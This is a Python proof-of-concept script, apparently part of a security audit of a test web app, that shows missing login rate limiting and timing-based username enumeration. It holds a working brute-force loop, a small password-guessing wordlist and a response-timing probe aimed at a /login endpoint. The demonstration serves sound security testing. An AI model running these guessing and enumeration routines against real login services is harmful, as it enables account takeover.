"""Breaker 2: No login rate limiting / lockout + username enumeration via response timing.

Root cause (white-box): app.py /login handler (lines 369-380) has no attempt counter, delay,
lockout or CAPTCHA. It also returns early when the username does not exist, skipping the
100,000-iteration PBKDF2 in verify_pw(); valid usernames therefore take measurably longer
to reject than invalid ones, even though both return the same "Invalid credentials" message.
"""
import statistics
import time

import requests

from common import BASE, CREDS, banner, check_target, show, step, verdict

ATTEMPTS = 200
SAMPLES = 25

banner("BREAKER 2: Unlimited password guessing + timing-based username enumeration")
check_target()

step(1, f"Send {ATTEMPTS} wrong passwords for user1 as fast as possible")
codes = {}
t0 = time.perf_counter()
for i in range(ATTEMPTS):
    r = requests.post(f"{BASE}/login", json={"username": "user1", "password": f"wrong-guess-{i}"})
    codes[r.status_code] = codes.get(r.status_code, 0) + 1
elapsed = time.perf_counter() - t0
print(f"    Status codes returned: {codes}")
print(f"    {ATTEMPTS} guesses in {elapsed:.1f}s = {ATTEMPTS/elapsed:.0f} guesses/sec, single thread")
no_429 = 429 not in codes and set(codes) == {401}

step(2, "Immediately try the correct password - is the account locked?")
r = requests.post(f"{BASE}/login", json={"username": "user1", "password": CREDS["user1"]})
show(r)
not_locked = r.status_code == 200

step(3, "Dictionary attack demo: small wordlist with the real password at position 6")
wordlist = ["password", "123456", "User1Pass!", "user1", "Password2026!", "User1Pass!2026", "qwerty"]
for i, guess in enumerate(wordlist, 1):
    r = requests.post(f"{BASE}/login", json={"username": "user1", "password": guess})
    print(f"    guess {i}: {guess!r:<18} -> HTTP {r.status_code}")
    if r.status_code == 200:
        print("    Password found; attacker now holds a valid session cookie.")
        break

step(4, f"Timing: {SAMPLES} failed logins each for real vs. fake usernames")


def median_ms(username):
    times = []
    for _ in range(SAMPLES):
        t = time.perf_counter()
        requests.post(f"{BASE}/login", json={"username": username, "password": "not-the-password"})
        times.append((time.perf_counter() - t) * 1000)
    return statistics.median(times)


results = {u: median_ms(u) for u in ["user1", "admin", "nosuchuser", "fakeadmin99"]}
for u, ms in results.items():
    kind = "EXISTS" if u in CREDS else "does not exist"
    print(f"    {u:<12} ({kind:<14}) median response: {ms:6.1f} ms")
real = min(results["user1"], results["admin"])
fake = max(results["nosuchuser"], results["fakeadmin99"])
enumerable = real > fake * 2
print(f"    Slowest fake username: {fake:.1f} ms | fastest real username: {real:.1f} ms "
      f"-> {real/fake:.1f}x difference")

verdict(
    no_429 and not_locked,
    f"{ATTEMPTS} consecutive failures produced no throttling, lockout or 429, and the correct "
    "password still worked right after. "
    + ("Valid usernames are also distinguishable by response time, so an attacker can first "
       "enumerate accounts, then brute-force them." if enumerable else ""),
)
